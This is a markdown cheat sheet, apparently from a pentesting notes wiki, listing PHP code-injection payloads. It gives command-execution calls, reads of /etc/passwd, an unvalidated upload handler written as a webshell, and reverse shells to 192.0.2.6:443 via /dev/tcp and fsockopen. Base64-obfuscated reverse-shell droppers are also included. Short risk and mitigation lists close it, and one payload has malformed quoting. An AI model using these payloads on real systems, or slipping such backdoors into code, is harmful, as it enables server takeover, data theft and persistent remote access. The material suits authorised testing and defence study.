# Code Injection Payloads

## 1. Command Execution Functions

- `system("id")`, `exec("id")`, `shell_exec("id")`, `passthru("id")`
Execute the `id` command on the server shell to display user and group information. Different PHP functions for executing shell commands produce variations in output handling.
- `exec("ping -c 4 192.0.2.6")`
Runs a ping command to the IP `192.0.2.6` to check network connectivity.
- ````id````
Executes shell commands inline using backtick operator, returning their output.

```php
system("id")  
exec("id")  
shell_exec("id")  
passthru("id")  
exec("ping -c 4 192.0.2.6")  
`id`  
echo `id`
```


### 2. File Reading

- `file_get_contents("/etc/passwd")`, `echo file_get_contents("/etc/passwd")`, `readfile('/etc/passwd')`
Read and output the contents of the critical password file on Unix/Linux systems, exposing sensitive user information.

```php
file_get_contents("/etc/passwd")  
echo file_get_contents("/etc/passwd")  
readfile('/etc/passwd')
```

### 3. Process Execution

- `pcntl_exec("/usr/bin/uptime")`
Replaces current process with the `/usr/bin/uptime` system command; rarely used but can execute OS commands.

```php
pcntl_exec("/usr/bin/uptime")
```

### 4. File Writing

- Writing plain text to a file:

```php
$file = fopen("test1.txt","w"); echo fwrite($file,"Hello World. Testing!"); fclose($file);
```

- Writing PHP info file:

```php
$file = fopen("phpinfo-1.php","w"); echo fwrite($file,"<?php phpinfo(); ?>"); fclose($file);
```

- Writing a file upload handler (creates `upload2.php`):
This writes an HTML form and PHP code that allows file uploads with no validations, posing a security risk due to arbitrary file upload.
- Writing a PHP reverse shell (creates `pshell.php`):
Writes PHP code that attempts to open a network socket to attacker IP and provides shell access.

```php
$file = fopen("test1.txt","w"); echo fwrite($file,"Hello World. Testing!"); fclose($file)  
```

```php
$file = fopen("phpinfo-1.php","w"); echo fwrite($file,"<?php phpinfo(); ?>"); fclose($file)
```

```php
$file = fopen("upload2.php","w"); echo fwrite($file,'<html><form action="upload2.php" method="post" enctype="multipart/form-data">Select image to upload: <input type="file" name="fileToUpload" id="fileToUpload"><input type="submit" value="Upload" name="submit"></form></html><?php if(isset($_POST["submit"])){ $file_name = $_FILES["fileToUpload"]["name"]; $file_tmp_name = $_FILES["fileToUpload"]["tmp_name"]; if (move_uploaded_file($file_tmp_name, "./" . $file_name)) { echo "ok"; } } ?>'); fclose($file)
```


```php
$file = fopen("pshell.php","w"); echo fwrite($file,"php -r '$sock=fsockopen('192.0.2.6',443);`/bin/sh -i <&3 >&3 2>&3`;"); fclose($file)
```

### 5. File Upload Script `upload1.php`

- Provides a form for uploading a file.
- Moves the uploaded file to the server without validation.
- Echoes `"ok"` if successful.
- Typical vector for uploading malicious scripts if unchecked.

```php
<html>  
  
	<form action="upload1.php" method="post" enctype="multipart/form-data">  
  
		Select image to upload: <input type="file" name="fileToUpload" id="fileToUpload">  
  
		<input type="submit" value="Upload" name="submit">  
  
	</form>  
  
</html>  
  
<?php
  
	if(isset($_POST["submit"])) {
  
		$file_name = $_FILES["fileToUpload"]["name"];  
  
		$file_tmp_name = $_FILES["fileToUpload"]["tmp_name"];
  
		if (move_uploaded_file($file_tmp_name, "./" . $file_name)) { echo "ok"; } }
  
?>
```

```php
$file = fopen("upload2.php","w"); echo fwrite($file,'<html><form action="upload2.php" method="post" enctype="multipart/form-data">Select image to upload: <input type="file" name="fileToUpload" id="fileToUpload"><input type="submit" value="Upload" name="submit"></form></html><?php if(isset($_POST["submit"])){ $file_name = $_FILES["fileToUpload"]["name"]; $file_tmp_name = $_FILES["fileToUpload"]["tmp_name"]; if (move_uploaded_file($file_tmp_name, "./" . $file_name)) { echo "ok"; } } ?>'); fclose($file)
```

### 6. Reverse Shell Execution

- `<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.6/443 0>&1'") ?>`
Executes a classic bash reverse shell connecting back to the attacker's host.

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/192.0.2.6/443 0>&1'") ?>  
  
  
<?php
  
	$file = fopen("pshell.php","w");  
  
	echo fwrite($file, base64_decode("PD9waHAgZXhlYygiL2Jpbi9iYXNoIC1jICdiYXNoIC1pID4mIC9kZXYvdGNwLzE5Mi4xNjguMS42LzQ0MyAwPiYxJyIpID8+"));  
  
	fclose($file);  
  
?>
```

### 7. Writing Base64-Decoded PHP Reverse Shell

- Example writes base64-encoded PHP reverse shell payload to `pshell.php`, then decodes and executes it.
- Enables stealthy, obfuscated backdoor creation.

```php
$file = fopen("pshell.php","w"); echo fwrite($file, base64_decode("PD9waHAgZXhlYygiL2Jpbi9iYXNoIC1jICdiYXNoIC1pID4mIC9kZXYvdGNwLzE5Mi4xNjguMS42LzQ0MyAwPiYxJyIpID8+")); fclose($file);
```

```php
$file = fopen("pshell.php","w"); echo fwrite($file,base64_decode("PD9waHAKc2hlbGxfZXhlYygiL2Jpbi9iYXNoIC1jICdiYXNoIC1pID4mIC9kZXYvdGNwLzE5Mi4xNjguMS44LzQ0MyAwPiYxJyIpOwo/Pg==")); fclose($file)&run=run
```


### Summary of Risks and Purposes:

| Payload Type | Purpose / Risk |
| :-- | :-- |
| `system()`, `exec()`, etc. | Execute arbitrary OS commands; lead to Remote Command Execution |
| Backticks | Alternate command execution syntax |
| File reading methods | Expose sensitive system files (`/etc/passwd`) |
| File writing (`fopen`, etc.) | Write files (PHP scripts, uploads) enabling backdoors or malware |
| File upload handlers | Upload malicious files if unchecked |
| Reverse shells | Establish persistent remote control |
| Base64 encoding | Obfuscate payloads to evade detection |




### Security Implications

- All these payloads demonstrate how PHP can be abused to run arbitrary commands, upload malicious files, read sensitive data, and create remote shells.
- They are common in **web application attacks, post-exploitation, and backdoor persistence**.
- Protecting against these requires:
    - Disabling dangerous functions in PHP (`system`, `exec`, etc.) if not needed.
    - Validating and sanitizing all user inputs.
    - Disabling file uploads or strictly validating file types and sizes.
    - Employing Web Application Firewalls (WAFs) and code audits.
    - Running least privilege on web servers.



If a detailed mitigation guide or code examples on securing PHP apps against these payloads is needed, feel free to ask.

## Related
- [[Code-Injection]] — parent concept and exploitation walkthrough
- [[Command-Injection-Payload]] — adjacent OS-command injection payloads
- Remote-Code-Execution-to-Reverse-shell — escalate code execution to a shell
